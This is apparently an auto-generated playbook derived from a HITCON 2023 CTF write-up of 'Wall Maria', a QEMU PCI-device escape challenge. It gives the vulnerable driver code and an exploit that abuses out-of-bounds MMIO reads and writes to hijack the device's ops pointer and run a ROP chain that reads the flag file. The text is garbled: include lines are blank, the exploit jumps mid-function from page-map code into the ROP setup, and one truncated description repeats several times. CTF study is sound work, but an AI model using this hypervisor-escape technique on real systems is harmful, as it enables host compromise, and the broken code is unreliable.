# Full.Chain. .Wall.Maria

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2FE2BCC3433263A2`
> Repository: nobodyisnobody/write-ups
> Original path: Hitcon.Quals.2023/pwn/Full.Chain.-.Wall.Maria/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hitcon.Quals.2023/pwn/Full.Chain.-.Wall.Maria/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Hitcon.Quals.2023
**Difficulty:** 

## Description

was a part of the full chain exploits in Hitcon 2023 Quals. It is a very basic qemu escape challenge, that could be interesting as an introduction to qemu escape challenges. I did not have time to work on it during the ctf, so I did it after, just because I like qemu escapes.

## Concept

The challenge is a qemu pci driver, the author provided us the source code, so the reverse will be quick. Basically it's a basic qemu pci driver named maria, which initialize a structure like this: you can communicate with the driver via mmio memory mapped registers, you can see the device and the memory mapped zone below: the vulnerability is quick to spot too.. it's in the maria_mmio_readand maria_mmio_write functions, that are called when you read or write in the memory mapped region. basically you can transfer memory between a provided memory buffer, and the driver internal buffer defined in MariaState structure which has a fixed size of 0x2000 bytes. You can define the address of your m

## Objective

Reproduce the documented solution for Full.Chain. .Wall.Maria and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - So what is the vulnerability?
- 1 - So what is the vulnerability? (command 2)
- 1 - So what is the vulnerability? (command 3)
- 2 - So What's the plan ??

## Tools

file

## Phases

### analysis: 1 - So what is the vulnerability?

The challenge is a qemu pci driver, the author provided us the source code, so the reverse will be quick. Basically it's a basic qemu pci driver named maria, which initialize a structure like this: you can communicate with the driver via mmio memory mapped registers, you can see the device and the memory mapped zone below: the vulnerability is quick to spot too.. it's in the maria_mmio_readand maria_mmio_write functions, that are called when you read or write in the memory mapped region. basical

```c
#define BUFF_SIZE 0x2000

typedef struct {
    PCIDevice pdev;
    struct {
                uint64_t src;
        uint8_t off;
        } state;
    char buff[BUFF_SIZE];
    MemoryRegion mmio;
} MariaState;
```

### analysis: 1 - So what is the vulnerability? (command 2)

The challenge is a qemu pci driver, the author provided us the source code, so the reverse will be quick. Basically it's a basic qemu pci driver named maria, which initialize a structure like this: you can communicate with the driver via mmio memory mapped registers, you can see the device and the memory mapped zone below: the vulnerability is quick to spot too.. it's in the maria_mmio_readand maria_mmio_write functions, that are called when you read or write in the memory mapped region. basical

```bash
/root # lspci
00:01.0 Class 0601: 8086:7000
00:04.0 Class 0200: 8086:100e
00:00.0 Class 0600: 8086:1237
00:01.3 Class 0680: 8086:7113
00:03.0 Class 0200: 8086:100e
00:01.1 Class 0101: 8086:7010
00:02.0 Class 0300: 1234:1111
00:05.0 Class 00ff: 1234:dead   <--- the device maria
/root # cat /sys/devices/pci0000:00/0000:00:05.0/resource
0x00000000febd0000 0x00000000febdffff 0x0000000000040200
0x0000000000000000 0x0000000000000000 0x0000000000000000
0x0000000000000000 0x0000000000000000 0x0000000000000000
0x0000000000000000 0x0000000000000000 0x0000000000000000
0x0000000000000000 0x0000000000000000 0x0000000000000000
0x0000000000000000 0x0000000000000000 0x0000000000000000
0x0000000000000000 0x0000000000000000 0x0000000000000000
```

### analysis: 1 - So what is the vulnerability? (command 3)

The challenge is a qemu pci driver, the author provided us the source code, so the reverse will be quick. Basically it's a basic qemu pci driver named maria, which initialize a structure like this: you can communicate with the driver via mmio memory mapped registers, you can see the device and the memory mapped zone below: the vulnerability is quick to spot too.. it's in the maria_mmio_readand maria_mmio_write functions, that are called when you read or write in the memory mapped region. basical

```c
static uint64_t maria_mmio_read(void *opaque, hwaddr addr, unsigned size) {
    MariaState *maria = (MariaState *)opaque;
    uint64_t val = 0;
    switch (addr) {
        case 0x00:
            cpu_physical_memory_rw(maria->state.src, &maria->buff[maria->state.off], BUFF_SIZE, 1);
            val = 0x600DC0DE;
            break;
        case 0x04:
            val = maria->state.src;
            break;
        case 0x08:
            val = maria->state.off;
            break;
        default:
            val = 0xDEADC0DE;
            break;
    }
    return val;
}
```

### analysis: 2 - So What's the plan ??

Well the plan is simple, we first use the oob read to leak pointers of the MemoryRegion mmio, to calculate qemu binary mapping address, and the MariaStatestructure address in memory. Then we will use the oob write to modify mmiostructure. Let's have a look to the beginning of MemoryRegion mmiostructure: you can see the mmio.ops entry that points to another structure maria_mmio_ops that contains functions pointers to the read, write functions of the drivers. So we can forge a fake maria_mmio_ops

```c
gadget = progbase + 0x0000000000b1088a; /* push rax ; pop rsp ; mov eax, 1 ; pop rbp ; ret */
```

### analysis: 2 - So What's the plan ?? (command 2)

Well the plan is simple, we first use the oob read to leak pointers of the MemoryRegion mmio, to calculate qemu binary mapping address, and the MariaStatestructure address in memory. Then we will use the oob write to modify mmiostructure. Let's have a look to the beginning of MemoryRegion mmiostructure: you can see the mmio.ops entry that points to another structure maria_mmio_ops that contains functions pointers to the read, write functions of the drivers. So we can forge a fake maria_mmio_ops

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

unsigned char *mmio_mem;

#define PAGE_SIZE 0x1000

void mmio_write(uint32_t addr, uint32_t value) {
    *(uint32_t *)(mmio_mem + addr) = value;
}

uint32_t mmio_read(uint32_t addr) {
    return *(uint32_t *)(mmio_mem + addr);
}

void set_src(uint32_t value) {
    mmio_write(0x04, value);
}

void set_off(uint32_t value) {
    mmio_write(0x08, value);
}

void get_buff() {
    mmio_read(0x00);
}

void set_buff() {
    mmio_write(0x00, 0);
}

uint64_t gva2gpa(void *addr){
    uint64_t page = 0;
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd opaque
	uint64_t gadget = progbase + 0x0000000000b1088a; /* push rax ; pop rsp ; mov eax, 1 ; pop rbp ; ret */
	uint64_t pop_rdi = progbase + 0x0000000000632c5d; /* pop rdi ; ret */
	uint64_t pop_rsi = progbase + 0x00000000004d4db3; /* pop rsi ; ret */
	uint64_t pop_rdx = progbase + 0x000000000047f5c8; /* pop rdx ; ret */
	uint64_t pop_rax = progbase + 0x00000000003643a4; /* pop rax ; ret */
	uint64_t syscall = progbase + 0x00000000004a22ec; /* syscall; add cl, cl; ret; */
	uint64_t xchg_edi_eax = progbase + 0x00000000003584d5; /* xchg edi, eax ; ret */
	uint64_t xchg_edx_eax = progbase + 0x0000000000309c8a; /* xchg edx, eax ; ret */

    uint64_t *rop = (buff+(0x2000-0xf0)-0x700);
    *(unsigned long long *)(buff+(0x2000-0xf0)+0x48) =  ((mariastate+0x2a30)-0x800);	// replace maria->mmio by our gadget
    *(unsigned long long *)(buff+(0x2000-0xf0)+0x50) =  ((mariastate+0x2a30)-0x700);	// place to put our ROP
    *(unsigned long long *)(buff+(0x2000-0xf0)-0x800) = gadget;
    *(unsigned long long *)(buff+(0x2000-0xf0)-0x7f8) = gadget;

	strcpy(buff+(0x2000-0xf0)-0x500, "/home/user/flag");
	/*-------------------------------------  our ROP, in majesty... */
	/* open("/home/user/flag", O_RDONLY) */
	*rop++ = 0xdeadbeef;
	*rop++ = pop_rdi;
	*rop++ = ((mariastate+0x2a30)-0x500); 
	*rop++ = pop_rsi;
	*rop++ = 0;
	*rop++ = pop_rax;
	*rop++ = 2;
	*rop++ = syscall;
	/* read file */
	*rop++ = xchg_edi_eax;
	*rop++ = pop_rsi;
	*rop++ = ((mariastate+0x2a30)-0x400);
	*rop++ = pop_rdx;
	*rop++ = 0x100;
	*rop++ = pop_rax;
	*rop++ = 0;
	*rop++ = syscall;
	/* write content to stdout */
	*rop++ = xchg_edx_eax;
	*rop++ = pop_rdi;
	*rop++ = 1;
	*rop++ = pop_rax;
	*rop++ = 1;
	*rop++ = syscall;
	/* exit */
	*rop++ = pop_rax;
	*rop++ = 60;
	*rop++ = syscall;

	set_buff();
	set_off(0);

    munmap(mmio_mem, PAGE_SIZE*4);
    close(mmio_fd);
}
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Hitcon.Quals.2023/pwn/Full.Chain.-.Wall.Maria/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hitcon.Quals.2023/pwn/Full.Chain.-.Wall.Maria/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
